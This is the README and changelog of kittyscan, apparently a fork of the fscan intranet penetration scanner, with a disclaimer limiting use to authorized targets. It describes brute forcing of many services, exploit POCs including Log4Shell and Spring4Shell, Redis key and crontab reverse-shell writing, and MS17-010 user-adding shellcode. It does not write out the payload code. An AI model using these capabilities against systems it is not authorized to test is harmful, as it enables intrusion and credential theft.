# kittyscan v1.4
[中文][url-doczh]

> **This project is a fork of [fscan](https://github.com/shadow1ng/fscan) 1.8.4** (MIT License · Copyright (c) 2021 shadow1ng).
> The original copyright and license notice are retained — see [LICENSE.txt](LICENSE.txt).
> All differences from the upstream project are listed in **Section 3: What's new and fixed vs fscan 1.8.4**; per-release details for the v1.0 / v1.1 stage are in [CHANGELOG_v1.0.md](CHANGELOG_v1.0.md).
>
> ⚠️ **Disclaimer**: This tool is intended ONLY for use in environments where you have obtained explicit authorization. Scanning or attacking unauthorized targets is prohibited; any consequences arising from misuse are the sole responsibility of the user.

# 1. Introduction

An intranet comprehensive scanning tool, convenient for one-click automatic and omnidirectional scanning.
It supports host alive detection, port scanning, brute forcing of common services, MS17-010, Redis batch public key writing, scheduled-task reverse shell, reading Windows NIC information, web fingerprinting, web vulnerability scanning, NetBIOS detection and domain controller identification.

On top of fscan 1.8.4, kittyscan keeps improving in five directions:

- **Wider coverage**: 24 → 41 service plugins, 386 → 688 → **701** POCs, 21 → 143 → **186** default ports (**352** once web ports are merged), password dictionary 70 → 100+ → **184**, SNMP community 17 → **35**, expanded brute-force services; from v1.3 the web fingerprint rules grow 206 → 7,611 (brand-family merged groups plus long-tail products; identification only, no POC convergence mapping);
- **More accurate detection**: fingerprint rules and POC false positives tightened against nuclei templates (3 dead rules revived, high-FP POCs removed); detection details fixed across the board (response-header key case, GBK encoding, timeouts);
- **More stable**: fixed database brute-force hangs (no IO timeout), RDP brute-force deadlock, 727 concurrency DATA RACEs and Redis RESP parsing corruption — verified with `-race`, real-world environments and a target machine.
- **Identify-driven dispatch (core of v1.3)**: a new service-identification layer probes every open port (banner / protocol / TLS), prints a `[port] ip:port(service)` suffix and **dispatches the matching brute-force / unauthorized-access plugin**; on failure it falls back to WebTitle + port-table dual-track defaults. Measured against 14 services on Quake at non-standard ports: 90%~100% identification on live, feature-bearing targets.
- **Faster, stealthier scans (core of v1.4)**: a masscan-style asynchronous SYN half-open engine for Windows (pure Go P/Invoke straight against Npcap, **CGO=0 and the six-platform build unchanged**), SYN-first by default with automatic fallback to connect when privileges/Npcap are missing (`-tcp` forces connect); path-tiered auto rate (3000pps on-link / 500pps via gateway, overridable with `-synrate`) plus 2 retransmissions per probe against public-internet loss; measured on the same gateway: SYN ~5.6s vs connect ~55.9s over ports 1-2000 (~10x), and 3/3 clean runs on a public 1-10000 range (see 3.2 / 3.4).

# 2. Functions

1. Information collection:

* Alive detection (ICMP / `-ping`)
* Port scanning (**SYN half-open engine first by default, v1.4**: Linux root, Windows admin + Npcap; auto-falls back to TCP Connect when unavailable; `-tcp` forces Connect)
* **Service identification (v1.3)**: every open port is probed (banner / active protocol probes for SSH/FTP/Telnet/VNC/Rsync/MySQL/MSSQL/PostgreSQL/MongoDB/Redis/Memcached/Kafka/RDP/AMQP plus TLS-Web/TLS-Redis/TLS-AMQP), printing a `[port] ip:port(service)` suffix and dispatching the matching plugin; on failure it falls back to WebTitle and the port table
* Pipeline scheduling: discovered ports immediately trigger WebTitle and service brute force in parallel

2. Brute force:

* Service brute force: SSH, SMB, RDP, **WinRM**, FTP, Telnet, VNC, SVN, LDAP, Elasticsearch, Tomcat, WebLogic, ActiveMQ, RabbitMQ, Kafka, Zookeeper, Rsync, SNMP, etc.
* Database brute force: MySQL, MSSQL, PostgreSQL, Oracle, Redis, MongoDB, etc.
* `-br N` per-host brute threads (effective for **all** brute modules, default 1 = serial)

3. System information & vulnerability scanning:

* NetBIOS detection, domain controller identification
* Collect NIC information
* High-risk vulnerability scanning (MS17-010, etc.)

4. Web detection:

* WebTitle detection
* Web fingerprinting (common CMS, OA frameworks, etc.)
* **Fingerprint-only modes**: `-m finger` (port scan first, then fingerprints), `-m fingeronly` (skip port scan, probe web ports directly)
* Web vulnerability scanning (WebLogic, Struts2, etc., xray-format POCs supported); DnsLog blind detection is **enabled by default** (`-nodns` disables it, `-ceye-key` / `-ceye-domain` override credentials)

5. Exploit:

* Write Redis public key / crontab reverse shell
* Execute SSH commands
* MS17017 exploitation (shellcode), e.g. adding users

6. Output & others:

* Tagged colored output: `[port]` / `[web]` / `[info]` / `[vul]`; a hit POC prints the full request, the matched expression and a response snippet
* `-json` NDJSON result output, `-silent`, `-nocolor`
* Graceful Ctrl+C shutdown (stop dispatching → flush in-flight results → print completion stats)
* Random scan delay (enabled by default, `-nodelay` disables), `-tls` min TLS version, `-maxconns` max connections per host, rotation of 7 recent User-Agents

# 3. What's new and fixed vs fscan 1.8.4

## 3.1 Scale comparison

| Item | fscan 1.8.4 | kittyscan v1.4 |
|---|---|---|
| Service plugins (`Plugins/*.go`) | 24 | **41** |
| POCs (`WebScan/pocs/*.yml`) | 386 | **701** |
| Web fingerprint rules (`RuleDatas` entries) | 206 | **7,611** |
| Default scan ports | 21 | **186** (352 once web ports are merged) |
| Go source lines | ~7,700 | **~22,300** |

Default behavior differences:

| Item | fscan 1.8.4 | kittyscan v1.4 |
|---|---|---|
| Default threads `-t` | 600 | 100 (stealthier) |
| Default output file `-o` | `result.txt` | `output.txt` |
| DnsLog blind detection | off by default (`-dns` enables) | **on by default** (`-nodns` disables) |
| Scan delay | none | random delay enabled (`-nodelay` disables) |
| Proxy flags | `-proxy` + `-socks5` | unified `-proxy` (scope by scheme, see 3.2) |
| Help | none | `-help` (Chinese) / `-hen` (English), both with examples |

## 3.2 New features

### SYN half-open scanning engine (v1.4 core)

> Upstream fscan only has TCP connect. v1.4 adds a **masscan-style asynchronous stateless SYN engine for Windows** (`Plugins/synasync.go` + `Plugins/synasync_windows.go`, pure Go P/Invoke straight against Npcap/wpcap — **no cgo; CGO=0 and the six-platform cross-build pipeline unchanged**; neither upstream nor v1.3 contains these files):

- **SYN-first by default with automatic fallback**: with no flags the half-open engine is tried first; without root/admin/Npcap the concrete reason is printed and the scan falls back to TCP connect (identical result semantics); `-tcp` forces connect, `-syn` is kept for compatibility
- **Stateless async send/receive (the masscan/zmap model)**: send queue + centralized reply matching + 100ms timeout/retry buckets + token rate limiting + a 300k in-flight cap; every probe gets its initial SYN plus **2 retransmissions** (~0.5s / 1.5s later, both inside the `-time` window) to match the kernel stack's retransmission cadence
- **Path-tiered automatic rate**: 3000pps when every target is on-link, 500pps when any target crosses the gateway — public links drop bursts (measured: 3000pps missed 1-2 ports per run, 1000pps 2/3 clean, 500pps 3/3 clean); an explicit `-synrate` always wins, negative means unlimited
- **Full layer-2 stack**: GetBestRoute for routing → system ARP table (GetIpNetTable, 3s snapshot) first → SendARP fallback (5min positive / 5s negative cache) → `net.Interfaces` for the source MAC; local/loopback targets automatically fall back to connect
- **Low footprint**: a detected-open port is closed immediately with an RST (seq taken from the SYN-ACK ack, RFC793-acceptable), so the peer never keeps an ESTABLISHED entry; `KITTYSYN_DEBUG=1` prints millisecond-stamped diagnostics while normal mode keeps the engine silent
- **Linux untouched**: `-syn` keeps the existing per-port raw socket implementation (`synscan_linux.go` unchanged)

### Identify-driven dispatch (v1.3 core)

> Upstream fscan dispatches blindly by port table (port 22 ⇒ SSH dictionary). From v1.3 identification comes first (`Plugins/identify.go`, which does not exist upstream):

- **Three-stage identification**: stage 1 opens the connection and sends an HTTP GET while reading server-first banners (SSH/FTP/Telnet/VNC/Rsync/MySQL/MariaDB/SMTP classified by response) → stage 2 active protocol probes (Redis/Memcached/MongoDB/MSSQL/PostgreSQL/Kafka/RDP/AMQP, **8 probes run concurrently** — total time sum → max) → stage 3 TLS probes (TLS-Web / TLS-Redis / TLS-AMQP)
- **Single-line output**: `[port] ip:port(service)` (e.g. `[port] 5.161.195.106:22(ssh)`, web normalized to `http`; fingerprint `[info]` and `[web]` unchanged)
- **Precise dispatch**: on a hit, `ServicePluginKey` invokes the matching brute-force / unauthorized plugin directly — **non-standard ports (2222/6380/13389/27018…) all trigger**, no fixed port table required; on failure it falls back to the original path (WebTitle + port-table defaults)
- **Dual-track port table**: identify-covered services keep only one fallback port; services identify can never detect (Oracle/LDAP/SNMP/SVN/ActiveMQ/RTSP — no probe) keep the full non-standard fallback set, removing "scanned but nothing dispatched"
- **Measured on the public internet**: Quake 14 services × 60 assets each at **non-fallback ports** — 90%~100% identification on live feature-bearing targets (see 3.4)

### New service plugins (24 → 41)

> None of the plugins below exist in upstream fscan 1.8.4. They extend coverage so that common high-value middleware, databases, storage and remote-management services are checked for **unauthorized access and weak credentials**.

| Plugin (port) | Function | Why it was added |
| --- | --- | --- |
| Elasticsearch (9200) | Unauthorized access check + Basic Auth brute force | Cloud-native / log stores are frequently left open |
| Tomcat (8080) | Manager Basic Auth brute force | Very common Java middleware weak passwords |
| WebLogic (7001) | Console form-login brute force | High-value Chinese Java middleware |
| ActiveMQ (8161/61616) | Unauthorized check + console brute force | Message-queue exposure and weak passwords |
| VNC (5900) | RFB protocol DES-encrypted brute force | Remote desktop weak passwords |
| SVN (3690) | HTTP OPTIONS probe + Basic Auth brute force | Source-code disclosure entry point |
| LDAP (389/5000/636) | Native LDAP Bind brute force | Credential spraying in domain environments |
| Zookeeper (2181) | `ruok` four-letter command / unauthorized check | Distributed-coordination exposure |
| Kafka (9092) | Metadata request unauthorized check | Message-queue exposure |
| RabbitMQ (15672) | HTTP API `/api/overview` unauthorized check | Management console exposure |
| Rsync (873) | Protocol handshake, module listing and brute force | Backup / source-code leakage |
| Telnet (23) | TCP connect + brute force | Weak passwords on plaintext protocols |
| SNMP (161/UDP) | UDP GET sysDescr, community brute force | Network-device information leakage |
| RTSP (554) | Streaming protocol probe and brute force | Camera / streaming weak passwords |
| WinRM (5985/5986) | WS-Man + full NTLM Type1/2/3 brute force | Windows remote-management weak passwords (canary-guarded against false positives) |

### Other new capabilities

* **SNMP dispatch-chain fix (2026-12-04, a defect in this project itself)**: the port scanner only sends TCP, so UDP/161 could never be marked "open" → `SnmpScan`, registered in `PluginMap["161"]`, **never executed even once** (measured: `-h x -p161 -m snmp` produced `0/0`, while the same target only produced results when written as `ip:161` in a `-hf` file). Fix: added `common.UDPPorts` / `UDPCandidates()` (honours `-pn`, recognises explicit `-p/-pa/-portf` ports, capped at 8 per host so `-p 1-65535` cannot flood every host), then an **SNMP probe** runs against each candidate after the port scan (first 3 community strings × `Timeout/12` ≈ 250ms each, **accepting any valid reply** — an RFC-compliant agent answers with an error PDU even for a wrong community, so **responding devices are never missed**), and **only a hit is dispatched and tagged**: `identify` labels it `(snmp)` and dispatches straight through `ServicePluginKey` (**non-161 ports work too**), while the inevitably-failing webtitle is skipped; a miss dispatches nothing and prints no `[port]` (no false positives), costing ~0.8s per host. Miss boundary: a **dropping agent** (silently discards wrong communities) whose community is outside the first 3 dictionary entries — but such a device would be stopped by `ErrJudge` after 3 consecutive timeouts even if the brute force ran, exactly like the existing brute behaviour, so this is not a new miss. Measured across 7 cases: with an agent on 161 and on non-standard 1161 both print `[port] ... (snmp)` + `[vul] community: public`, with no agent there is no output at all, `-m snmp` (without `-p`) goes from `0/0` to producing results, and HTTP / explicitly-closed ports regress normally. **Attribution: `grep` over the whole of fscan 1.8.4 finds no SNMP/UDP dispatch code at all, so this is a fix to this project's own SNMP capability and is not counted as a "fix relative to upstream".**
* **Fingerprint-only modes**: `-m finger` / `-m fingeronly` (fingerprints only, no POC, no brute force)
* **SYN half-open scanning (default engine, v1.4)**: SYN half-open is tried first by default (Linux root raw sockets; Windows x64/arm64 uses a Npcap-backed async engine in masscan style with `-synrate` rate limiting and auto retransmission), automatically falling back to TCP connect when privileges/Npcap are missing; `-tcp` forces TCP connect, `-syn` is kept for compatibility
* **Chinese / English help**: `-help` / `-hen`, every flag comes with examples
* **Overridable blind-scan credentials**: `-ceye-key` / `-ceye-domain`
* **Unified `-proxy` entry**:
  * `-proxy http://...` → HTTP (Web/POC) egress only; port scanning and brute-force TCP traffic stays direct;
  * `-proxy socks5://...` → global proxy; all TCP dials and web/POC requests go through it (ICMP probing is skipped automatically);
  * also accepts `host:port`, bare port, `-proxy 1` (Burp) and `-proxy 2` (SOCKS5) shortcuts; **the former `-socks5` flag was merged into this flag — rewrite old scripts as `-proxy socks5://...`**
* **Output enhancement**: tagged colored output; hit POCs print the full request, match expression and response snippet
* **Intranet unauthorized-access enumeration (v1.4, 2026-11-07)**:
  * **LDAP anonymous readability check** (`Plugins/ldap.go` `LdapAnonEnum`, called at the top of `LdapScan`, also runs with `-nobr`): anonymous simple bind → RootDSE to fetch `namingContexts` (**used only to pick the search base, never reported by itself** — AD/OpenLDAP allow anonymous RootDSE reads by default, that is normal) → subtree search on that base for `(objectClass=user)`/`(objectClass=person)`, reported as `[vul] LDAP ... anonymous bind 可匿名读取用户条目` **only when ≥1 entry actually comes back**; covers 5000/389/636 (636 over TLS), hand-written BER codec validated against RFC 4511, any parse failure is silent and never panics
  * **SMB null-session share enumeration** (new file `Plugins/smbnull.go`, called at the top of `SmbScan`, also runs with `-nobr`): go-smb2 opens a session twice — empty user then guest — and calls `ListSharenames()` (IPC$→srvsvc→NetShareEnum); reported as `[vul] SMB ... null session 可枚举共享` **only when share names really come back**; dial failure / null session disabled / enum failure / zero shares are all silent (hardening a server against null sessions is normal, no log spam), every connection and session is `defer`-closed with an absolute deadline
  * Complements the existing coverage (FTP anonymous, Redis/ES/MongoDB/Memcached/Kafka/Zookeeper/RabbitMQ/ActiveMQ/RTSP/Rsync/SVN unauthorized checks) — unchanged
* **Structured HTML report (v1.4, `-o report.html`)**: when the output file ends with `.html`/`.htm` the report is rendered as HTML with separate sections for **vulns / web fingerprints / ports / alive hosts / other output** (nav bar with counts), each section offering search, pagination and "copy section"; large results stay fast thanks to four measures — data embedded as JSON only (tiny initial DOM), sections rendered lazily on first expand, a fixed **200 rows per page**, and POC request/response evidence collapsed by default; during the scan the whole file is atomically replaced every 3s (write `.tmp`, then rename — always a complete document, the page shows "scanning in progress"), and the run's end (or Ctrl+C) sets `done=1`; with both `-json` and `.html` the HTML report wins; any other extension (`.txt`, ...) keeps the original line-by-line append behavior unchanged
* **Intranet ammo POCs (2026-11-07, 690 → 701, +11)**: Log4Shell `CVE-2021-44228` (one parameter point plus 18 injected headers, pure OAST detection), Spring4Shell `CVE-2022-22965`, WebLogic `CVE-2020-14882` (double-encoded console traversal + `FileSystemXmlApplicationContext` callback, additionally requiring `ADMINCONSOLESESSION` in the response header — both conditions AND), Struts2 `S2-057 CVE-2018-11776` (`/etc/passwd` echo matched by `root:*:0:0:` plus 200), Docker Remote API 2375 unauth, Kubelet 10250 `/pods` and apiserver `/api/v1/pods` unauth, HDFS NameNode `/jmx` unauth, Prometheus `/api/v1/targets` unauth, Consul `/v1/health/service/consul` and `/v1/kv/?recurse` unauth, Yarn `new-application` unauth (RCE by design). **Every entry was sourced before being written** (nuclei-templates raw / official API docs / Apache source comments / vulhub), every matcher contains component-specific fields, and all 11 were positively verified against fake servers or by confirming the payload actually leaves the scanner; the 3 OAST-based ones need egress — with `-nodns` on an isolated intranet they are skipped outright (`check.go` `skip_nodns`), no waiting and no outbound calls
* **Ports / dictionaries / POCs**: default ports 21 → 143 → 186 (2026-11-07 intranet ammo expansion: +43 intranet-high-frequency ports that were missing from **both** port tables — AD Global Catalog 3268/3269, K8s 2376/2380/4194/10255/10256, monitoring 5601/9600/9700/3001, big data 50070/9870/16010-16030/4040/5984/9042, mail 25/1025/1352/1883, shared storage 3260/548/631/515, ICS 102/502/2404/44818/47808/1962/10242, surveillance 34567/37777/37778/6036, VPN 1194/10443, DB2 50000; 352 ports with web ports merged); password dictionary 70 → 100+ → 184 (year variants, keyboard sequences, service defaults) plus account dictionaries for 9 new services plus **16 service-specific passwords** (Oracle `change_on_install/manager`, ES `changeme`, Tomcat `s3cret/role1`, Redis `foobared`, WebLogic `welcome1`, ...) plus **`ServicePassLimit` layered capping** (all 24 brute-force loops now go through `common.PassDict(service)`: service-specific first, then global, truncated per service — bigger dictionaries without inflating brute-force volume; passwords appended with `-pwda` are placed first so they are never truncated) plus SNMP community 17 → 35 (huawei/h3c/ruijie/sangfor/zte/nms/snmpd/gateway/cctv vendor defaults); POCs 386 → 688 → 701 (Spring Actuator, VMware, Nacos, Chinese OA/CMS, ...), high-FP POCs vetted at intake (11 that only checked `status=200` dropped)
* **Time-based blind SQLi support**: POC rule `response.duration >= seconds`
* **POC field extensions**: `response.raw_header` (raw response headers) and `output` variable extraction, so POCs can match more precisely and pull values into follow-up requests
* **POC rule short-circuit fields**: `stop_if_match` (stop on match and count the group as hit, the OR-style "found it, wrap up") / `stop_if_mismatch` (stop on mismatch, same as the default sequential-AND behavior), semantics aligned with afrog/xray
* **POC bases support a path prefix**: when the original URL carries a subdirectory, both the root and that directory are scanned — `-u http://h/app/dev/api/login.html` hits `http://h/` **and** `http://h/app/dev/api/` (this part is unaffected by `-no302base`)
* **Redirect-derived POC bases** (enabled by default, disable with `-no302base`): on top of the two bases above, a same-host jump into a subdirectory adds that directory prefix (e.g. `http://host/dev/`), a jump to a root-level file adds nothing; a cross-host jump adds the new host's root only (its path depth ignored)
* **Graceful Ctrl+C**: stop dispatching → flush in-flight results (8s guard) → print completion stats → exit code 130
* **Engineering**: `build.py` one-shot multi-platform build (optional UPX, skipped automatically when not installed)
* **SMB dual-protocol auto-routing (v1.3)**: the 445 branch dispatches four ways (Web + MS17-010 + SMB brute force + **SmbGhost check — upstream shipped that `AddScan("1000002"...)` line commented out**); `smb_probe` dialect detection (reuses the negotiate packet, reads the `\xffSMB`/`\xfeSMB` magic) routes to the smb1 (stacktitan) / smb2 (go-smb2) backend so the dictionary runs once instead of twice; `-hash` goes straight to smb2 and `-m smb2` keeps its old meaning
* **Three POC-convergence policies (v1.3)**: ① fingerprint-converged rounds always merge a fixed **generic whitelist** (`sensitive-file-exposure`, `common-endpoint-exposure` and 3 more — otherwise a recognized site would skip `.git/config`, `/actuator` and other baseline probes) ② a fingerprint **with mapping but zero matching POCs falls back to the full set** (previously it silently ran nothing) ③ **multi-fingerprint union with de-duplication**: one round per base = the de-duplicated union of every fingerprint's POC set (previously K unmapped fingerprints meant K identical full-scan rounds; measured 1539 → 774 on a two-fingerprint page, full ⊇ converged so nothing is lost)
* **`-full` upgraded to forced full scan (v1.3)**: upstream only enabled all Shiro keys → now the strongest override at the top of `filterPoc`, **every URL runs all 688 POCs, skipping fingerprint convergence / `-pocname` filtering** (all-Shiro-keys behavior retained)
* **Web fingerprint library 206 → 7,611 rules (v1.3)**: two batches of 7,404 entries curated from the chunsou fingerprint set (brand-family merged groups plus long-tail products), keyword-level quality filtering (≥6 chars or path-bearing), `icon_hash` and short-keyword entries excluded, family/solo de-duplication; **identification only — `PocDatas` convergence table untouched** (worst case of a false positive is a mislabeled `[info]` plus one full-scan round, never a miss)
* **RST close for connect scans (v1.3)**: `SetLinger(0)` closes with RST instead of entering TIME_WAIT, preventing local-port exhaustion (≈16k dynamic ports on Windows → `WSAEADDRNOTAVAIL` misses) on large port ranges; TIME_WAIT control test shows 0 added by the scanner

## 3.3 Fixes and improvements vs fscan 1.8.4

> The table below is a consolidated list measured against upstream 1.8.4 (implementation details of the new plugins are out of scope here — see 3.2 for their function and purpose).

| Category | Fixes and improvements |
| --- | --- |
| Stability | Postgres/MySQL/MSSQL had no IO timeout → brute force **hung forever** on unresponsive targets (blackhole measured 30s+ hang → clean 2.2s exit); RDP brute force deadlocked on success (`brlist` made buffered so both paths finish); DATA RACEs on the RDP connection path → `-race` re-tests back to zero (727 before the fix); CIDR `/7`~`/0` expanded without limit causing OOM → cap of 65536 with an explicit message, target skipped |
| Crash isolation (2026-12-04) | **A panic inside a grdp listener killed the whole scanner process** (reproduced with the identical stack on `fscan 1.8.4`): `callListeners` runs every listener in its own goroutine (`emitter.go:201`) and only recovers when a `RecoverWith` handler was set (`emitter.go:207`) — the library never sets one, so when a server's GCC reply omits `ServerSecurityData`, `mcs.go:408` puts a nil into `serverData[1]`, `sec.go:460` decides standard RDP security is in use and calls `sendClientRandom()`, and `sec.go:630` reads `ServerRandom` at offset 0x10 of a nil pointer → nil pointer dereference, process dies (the user's live `-hf xxx.txt` run crashed the moment it hit a fake RDP port). Fix: attach the library's own recovery handler to all five emitters (`tpkt/x224/mcs/sec/pdu`), convert the panic into `ErrRdpProtocolBroken` and **stop the remaining brute force on that target immediately** (no spinning through the whole dictionary, no process crash). Verification has two layers: (1) the stack is triggered with the production topology and the panic is asserted to be captured by the recovery handler; (2) a byte-level fake RDP server (X.224 Connection Confirm → MCS Connect-Response with deliberately junk GCC → AttachUserConfirm → two ChannelJoinConfirms) triggers the same crash through the **real `RdpConn/Login` path** and `ErrRdpProtocolBroken` is asserted to be returned (verification scripts are not kept in the repo) |
| `-hf` target parsing (2026-12-04) | (1) **Explicit targets were silently swallowed**: the `-m portscan` early return sat *before* the `-hf` `ip:port`/`cidr:port` handling (upstream `scanner.go:42-45` returns first, `:47` handles HostPort afterwards), so the same mixed file yielded only 4 targets under `-m portscan` but 6 under `-m all` → the HostPort dispatch was extracted into a `dispatchHostPort` closure called once before the early return (it nils `common.HostPort` afterwards, so the second call is a no-op and every other mode is unchanged); both modes now emit all 6. (2) **Parse failures were silently dropped**: a URL line (contains `://`) falls into `parseIP`'s `Contains("/")` branch and dies silently inside `ParseCIDR`, and invalid IPs/CIDRs return nil just as silently (upstream `ParseIP.go:210-224` prints nothing for an empty `ParseIPs` result — `grep 跳过行` over upstream is 0) → every skipped line is now reported: URL lines are told to use `-u / -uf`, invalid lines to be a valid IP/CIDR/range/domain, invalid ports are counted too, and the summary reads "skipped N comment lines, fixed N space-separated IPs, skipped N invalid lines". Measured on a mixed file (ip / ip:port / cidr / cidr:port / range / domain / URL / comment / invalid port / invalid IP / oversized subnet): all warnings present, all 6 valid targets dispatched, `-m all` and no-`-hf` scans regress normally, four-platform build passes |
| Full-chain proxy (2026-12-04) | **`-proxy socks5://` claimed to be global, yet many dials bypassed it** (verified against upstream by grep: fscan's `-socks5` help says "will be used in tcp connection", but `net.DialTimeout/net.Dial` hits in its `Plugins` are `smb2.go`, `ms17010-exp.go`×3 and `NetBIOS.go:95` (UDP)) → collapsed into the single `WrapperTCP` dial point: (1) 9 raw TCP dials switched to `common.WrapperTcpWithTimeout` (ssh / ftp control+PASV / vnc / rsync×3 / rtsp×7 / smb2 / smbnull / ms17010-exp×3 / ldap, where LDAPS now does "unified dial first, then `tls.Client` handshake"); (2) `winrm`'s pinned `pin.DialContext` switched to `WrapperTcpWithTimeoutCtx` (ctx cancellation preserved); (3) the 7 self-built `&http.Client{}` (activemq/elasticsearch/rabbitmq/svn/tomcat/weblogic/winrm) now get `http.DefaultTransport` replaced by a SOCKS5-dialing clone via `EnableGlobalHTTPProxy` (**only under socks5 — without a proxy the Go-native implementation is byte-identical**); (4) SYN half-open packets cannot be proxied (that engine is a kittyscan v1.3 addition, absent upstream) → socks5 forces `TcpScan` with a notice, otherwise the default "SYN first" would bypass the proxy and yield `alive=0` empty scans on intranet targets; (5) UDP (SNMP/NetBIOS-137) has no ASSOCIATE in `x/net/proxy` → skipped with an explicit reason instead of silently timing out; (6) `flag.go` help text rewritten to the real coverage. **Verified**: a logging SOCKS5 server plus `-hf` dispatching 10 service targets → **884 `CONNECT`s** in the proxy log covering 21/22/445/554/873/5900/5985/8080/18999 (161 only saw identify's TCP banner probe; SNMP brute is skipped by design with a notice), HTTP errors literally read `socks connect tcp 127.0.0.1:1080->target`; under the proxy it prints "SYN disabled… falling back to TCP Connect" and reports `Scan mode: TCP Connect`; **no-proxy regression**: SYN-first default, `[port](snmp)`+`[vul]`, `[port](http)`+`[web]`+`[info]` all unchanged; **batch 2 · the four SQL drivers**: mssql/mysql/postgres/oracle previously used `sql.Open` and let the driver dial directly (the upstream four plugins do the same — grep-verified) → new `openSQL` in `Plugins/sqldial.go`: **without a proxy it still calls the original `sql.Open`, byte-identical**, while under socks5 mysql registers `RegisterDialContext("tcp",…)` and postgres/mssql/oracle inject one shared `sqlDialer` (a single type implementing all three driver interfaces) into their own Connector → everything lands on `WrapperTcp`; `gofmt`/`go vet`/`go test` plus four-platform builds pass |
| Missed detections & scope | Mismatched response-header key case raised `no such key`, permanently breaking ~30 POCs (incl. the upstream `alibaba-nacos` POC) → written under both canonical and lowercase keys; cross-host 302 sent POCs to an external domain while missing the original target → bases computed explicitly (see 3.2); `-hn` ignored `ip:port` targets from `-hf` (**authorization boundary**) → filtering moved to the `ParseIP` source; `-pa` broke port convergence; ICMP one-to-many mapping reported only one alive host for `localhost` + `127.0.0.1`; GBK pages missed Chinese fingerprints (upstream decoded after fingerprint injection) → decoding moved before injection; `-br` only honored for RDP upstream → extended to every brute module (~3.6x speedup); `-nobr` no longer implicitly skips vulnerability detection |
| False-positive control | Systematic fcgi false positives corrected; 5 fingerprint rules tightened (nuclei-template based) and 3 dead rules revived; Redis `-rf`/`-rs` skipped config recovery on errors → could overwrite the target's real public key, recovery now deferred over every return path |
| Output & interaction | `-silent` had only 1 honoring site upstream → now converged across 17 sites (status lines and load summaries silenced too); `-json` output guaranteed to be valid NDJSON; invalid parameters and targets now fail loudly instead of silently; `os.Stdout` flushing (upstream output lagged on Windows cmd); `-rf`/`-sshkey`/`-pocpath` accept BOM / UTF-16 encoded files; brute timeouts tiered (SSH 1s / others 2s) |
| Identification & brute force (v1.3) | all-or-nothing brute timeout (upstream `CheckErrs` stopped the whole target on the first error) → **stop only after 3 consecutive timeouts**, counters reset on auth rejection/success, fatal errors stop immediately (`ErrJudge`, wired into all 24 brute sites); server-first banner race (stage-1 sends GET first, peer RST drops the buffered banner → VNC/MySQL/FTP/Telnet misses) → stage-1b pure-read fallback; truncated MySQL greeting and host-not-allowed ERR packet (code 1130) misses → 1b trigger widened + ERR-packet detection; Telnet IAC first-byte check too narrow and text banners unrecognized → `Contains` IAC + keyword detection; stage-2 serial probe budget exhaustion (silent targets each burned 3s, `postgres`/`rdp` probes never reached) → 8 concurrent probes (sum → max: real RDP on 13389 went 0% → 80%, 5433 68% → 93%); SSH brute timeout 2s → 3s (public cross-province RTT) |

## 3.4 Verification

* **Full-chain socks5 proxy (2026-12-04)**: a logging SOCKS5 server plus `-hf` dispatching 10 service targets (21/22/445/554/873/5900/5985/8080/161/18999) → **884 `CONNECT`s** all through the proxy, with HTTP errors literally carrying `socks connect tcp 127.0.0.1:1080->target`; under the proxy it auto-prints "SYN disabled… falling back to TCP Connect" and reports `Scan mode: TCP Connect`; UDP services print "SNMP brute skipped … UDP ASSOCIATE"; **no-proxy regression** (SYN-first default, `[port](snmp)`+`[vul]`, `[port](http)`+`[web]`+`[info]`) all unchanged
* **Full-chain socks5 · the four SQL drivers (2026-12-04, batch 2)**: with the logging SOCKS5 all four brute forces traverse the proxy (errors read `socks connect tcp 127.0.0.1:1080->127.0.0.1:3306`, mysql 540 / psql 540 / oracle 640 / mssql 450 lines) while the **no-proxy control shows zero socks lines** and still reports `actively refused`; test-harness note for the record: on this machine Python blocking/non-blocking connect takes ~2 s against closed ports (Go takes 0–3 ms), which briefly mislabelled mysql/psql as `context deadline exceeded` — unrelated to product code, our wrapper measures +1 ms over native `x/net/proxy`
* Every batch passed **dual-platform builds (Windows + `GOOS=linux`)** with clean `gofmt` / `go vet`
* `-race` (CGO + GCC): RDP-path races **re-tested at 0 across 5 rounds** after the fix
* **RDP crash isolation (2026-12-04)**: a unit test reproduces the crash with the production topology (`sec.NewClient(mcs)` + `mcs.Emit("connect")`, `serverData[1]` passed as typed-nil to model a server that never sent security data) — the resulting stack matches the user's live crash **line for line** (`sec.go:630 +0x11a`, `addr=0x10`, `emitter.go:226/201`); with the recovery handler attached the same case captures `nil pointer dereference` and returns normally, `go test -race` passes, `gofmt`/`go vet` clean, `CGO=0` builds pass on windows+linux × amd64/386
* **RDP crash isolation — real-binary before/after (2026-12-04)**: with a byte-level fake RDP server (GCC deliberately omitting security data), the same command `-m rdp -tcp -np -t 1 -br 1 -debug 0` was run against the **old unfixed binary** (`output/kittyscan_win64.exe`, built 2026-11-12) and the **fixed build**: the old one died with `panic: runtime error: invalid memory address or nil pointer dereference [signal 0xc0000005 addr=0x10]` at `sec.go:630`, killing the whole process; the fixed one exits 0, still reports `[port]`, prints one line `已完成 0/1 [-] rdp 127.0.0.1:14014 协议响应不完整(库内panic已捕获)，停止该目标爆破: ... nil pointer dereference`, then `已完成 1/1` and finishes normally (note: the default `-debug 60` throttles progress logs, so error lines are suppressed during the first 60 seconds — use `-debug 0` for immediate output)
* Real-world verification: item-by-item checks against public assets and a Kali range (protocol-level comparisons)
* Target-machine tests: RDP / WinRM correct-password and concurrency on a Windows target (correct password prints `[vul]`, wrong password gives no false positives); full Redis matrix on Kali (public key / crontab written, target config restored)
* Local fake-range regression: POC bases, proxy scoping, rule short-circuit fields and redirect bases verified case by case
* **v1.3 identification chain**: Quake 14 services × 60 assets each at non-standard ports (**all outside fallback ports**, queried as `service:"x" and port:"<nearby non-standard>"`) — 90%~100% identification on live feature-bearing targets; low-score groups were sampled and attributed to dead assets / half-open silent drops (no response feature ⇒ correctly unidentifiable): redis 6380 went 18% → **100%** (TLS-Redis probe), rdp 13389 **0% → 80%** (concurrent stage-2), mysql 77% → 97%, telnet missed samples 2/2 fixed, TLS-AMQP hit on a real target
* **v1.3 fake-range tests**: six identification smokes (truncated MySQL / MySQL-ERR / VNC race / TLS-Redis / fake RDP / TLS-AMQP); TIME_WAIT control (3 entries after a normal FIN close vs 0 added by 5 scanner runs); multi-fingerprint union de-dup matrix (5 scenarios + coverage assertion: `gateway.php` hit exactly once)
* **v1.3 target machines**: real SMB1 on Win7 (dialect routing plus a bonus MS17-010 hit) and real RDP on Win11 (ErrJudge counter reset verified across 5/5 runs under NLA)
